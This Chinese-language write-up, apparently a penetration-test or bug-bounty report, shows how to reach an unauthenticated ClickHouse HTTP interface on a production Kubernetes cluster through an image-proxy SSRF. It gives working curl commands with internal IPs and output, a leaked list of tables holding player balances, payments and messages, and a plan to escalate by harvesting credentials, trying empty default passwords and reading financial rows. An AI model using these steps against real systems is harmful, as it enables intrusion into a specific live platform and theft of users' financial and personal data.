# ClickHouse HTTP 8123 未授权 —— /replicas_status?verbose=1 泄露生产全量表 schema
（经站点图片代理 GET-SSRF 从公网匿名访问内网 ClusterIP）

## 0. 结论
ClickHouse 的 HTTP 接口（默认 8123）在未启用用户认证时，一组内置 handler 对匿名请求开放：

| handler | 作用 | 是否泄露信息 |
|---|---|---|
| `/ping` | 健康检查 | 返回 `Ok.`，可作可达性判据 |
| `/play` | ClickHouse Play UI | 交互式查询页面（仍受查询鉴权约束） |
| `/dashboard` | ClickHouse Dashboard | 同上 |
| `/replicas_status?verbose=1` | 复制表状态 | **泄露全部 `库.表` 名**（无需 SQL） |

`/replicas_status` 只读本机元数据、不经过 SQL 解析层，所以即使 `/?query=` 被认证拦住，它依然匿名可读。

本次在生产实例（K8s ClusterIP `172.20.92.77:8123`，svc `clickhouse-http.clickhouse.svc.cluster.local`）拿到 **6 个库 / 124 张 Replicated 表**的完整清单。
注意：只有 **Replicated 引擎**的表会出现在这个清单里（普通 MergeTree 不出现），所以这是下限而非上限。

## 1. 前置条件
1. 有一条**会回显上游 2xx 响应体**的匿名 GET-SSRF。本例：
   `GET https://<site>/cdn/images/<任意hash>/?url=<URL编码的内网URL>`
   - hash 只作缓存键，**每次换随机值**，否则命中上一次的缓存（md5(url)）。
   - 该代理对上游非 2xx 一律回落到品牌页 404，所以只能读成功响应。
2. SSRF 出口网络能路由到目标 `IP:8123`（同 VPC / ClusterIP 可达）。
3. 本机存在系统级 HTTP 代理时必须 `curl --noproxy '*'` 直连站点，否则代理污染回显。
4. URL 参数用 `-G --data-urlencode` 编码，不要手拼 `%3F`。

## 2. 复现步骤

### 2.1 可达性（正向对照）
```bash
HASH=i$(date +%s%N)
curl -sS --noproxy '*' -G "https://<SITE>/cdn/images/$HASH/" \
  --data-urlencode 'url=http://172.20.92.77:8123/ping' \
  -w '\n[%{http_code} %{size_download}]\n'
```
预期：
```
Ok.
[200 4]
```

### 2.2 主判据：全量表清单
```bash
curl -sS --noproxy '*' -G 'https://<SITE>/cdn/images/i17805k1/' \
  --data-urlencode 'url=http://172.20.92.77:8123/replicas_status?verbose=1' \
  -o ch_rv.txt -w '%{http_code} %{size_download}\n'
```
本靶实际回显：`200 12624`

文件格式（每行一张表）：
```
datacore.acquisition_bucket_metrics_local:	Absolute delay: 0. Relative delay: 0.
datacore.player_balances_local:	Absolute delay: 0. Relative delay: 0.
...
```
解析：
```bash
grep -c 'Absolute delay' ch_rv.txt          # 表总数 -> 124
cut -d. -f1 ch_rv.txt | sort | uniq -c | sort -rn
# 75 datacore_dbt_prod_v2
# 32 datacore
#  7 discord
#  6 integrations
#  2 monkeytilt_core
#  2 datacore_dbt_prod
```

### 2.3 旁证：Play/Dashboard 也未鉴权
```bash
curl -sS --noproxy '*' -G "https://<SITE>/cdn/images/i17805a1/" \
  --data-urlencode 'url=http://172.20.92.77:8123/play' -o play.html -w '%{http_code} %{size_download}\n'
# 200 48131  <title>ClickHouse Play</title>

curl -sS --noproxy '*' -G "https://<SITE>/cdn/images/i17805a2/" \
  --data-urlencode 'url=http://172.20.92.77:8123/dashboard' -o dash.html -w '%{http_code} %{size_download}\n'
# 200 36604  <title>ClickHouse Dashboard</title>
```
拿到 Play UI 说明浏览器侧同样能走这条 SSRF 通道交互（但查询本身仍需通过 handler 鉴权）。

### 2.4 负向对照：查询执行面受保护
```bash
curl -sS --noproxy '*' -G "https://<SITE>/cdn/images/i17805d9/" \
  --data-urlencode 'url=http://172.20.92.77:8123/?query=SELECT%201' -o ch_E.txt -w '%{http_code} %{size_download}\n'
# 404 7194  （品牌页，即上游非 2xx）

# 同代理打一个必然带 query string 的第三方，验证代理没有吞 query string
curl -sS --noproxy '*' -G "https://<SITE>/cdn/images/i17805e1/" \
  --data-urlencode 'url=http://prometheus.mt-prod.<...>.pro/api/v1/query?query=1' -w '\n[%{http_code}]\n'
# 200 application/json
```
推论：代理转发 query string 正常 ⇒ `/?query=` 失败发生在 ClickHouse 侧，需要用户认证（`datacore_app`）或改用 POST `/`（`X-ClickHouse-User` / `X-ClickHouse-Key`）。

## 3. 本次泄露的敏感表（资金 / 玩家 / 集成）
- `datacore.player_balances_local` —— 玩家余额
- `datacore.player_payment_transactions_local` —— 支付流水
- `datacore.player_manual_adjustment_transactions_local` —— 人工调账
- `datacore.raw_transactions_local` —— 原始交易
- `datacore.wallet_balance_snapshots_local` —— 钱包余额快照
- `datacore.players_local` / `datacore.profile_history_local` —— 玩家主数据 / 资料变更历史
- `integrations.gmail_messages` / `integrations.telegram_messages` / `discord.messages` —— 第三方消息集成（可能有客服/运营对话与凭据线索）

## 4. 常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 404 + 品牌页（数千字节 HTML） | 上游返回非 2xx，代理吞掉 | 确认 handler 路径拼对；换 URL 编码；确认 IP:端口可达 |
| 返回上一次的内容 | 图片代理按 hash 缓存 | 每次换随机 hash |
| `/replicas_status` 200 但为空 | 实例无 Replicated 表 | 换 `/?query=...`（需认证）或看 `/dashboard` |
| 本机 curl 报 502 | 系统代理接管 | 加 `--noproxy '*'` |
| 82 端口通但无响应 | 8123 只监听 127.0.0.1 或 NetworkPolicy 限制 | 用同集群内 Pod / 另一条 SSRF 落地 |

## 5. 后续路径（本次未打通，记作未成功）
1. **认证获取**：K8s `kube_secret_info` 的 Secret 名称清单 → 逐个取；Flower 里的 Django `config.settings.production` 已有 ClickHouse 端点与密钥键名（值被掩码）；Pod 环境变量/进程 cmdline。
2. **POST 查询**：`POST /?query=SELECT...`，带 `X-ClickHouse-User: datacore_app` / `X-ClickHouse-Key: <pwd>`，或 `default` 用户试空口令。
3. **落到资金面**：确认 `player_balances_local` 的分区/排序键与主键后，重点读 `player_payment_transactions_local`（出款流水、通道字段）与 `player_manual_adjustment_transactions_local`（人工调账，常是风控阈值与限额的来源）。
4. 判据：能返回**数据行**才算从 schema 泄露升级为数据泄露；仅 schema 请维持 unauthorized/info-leak、high。
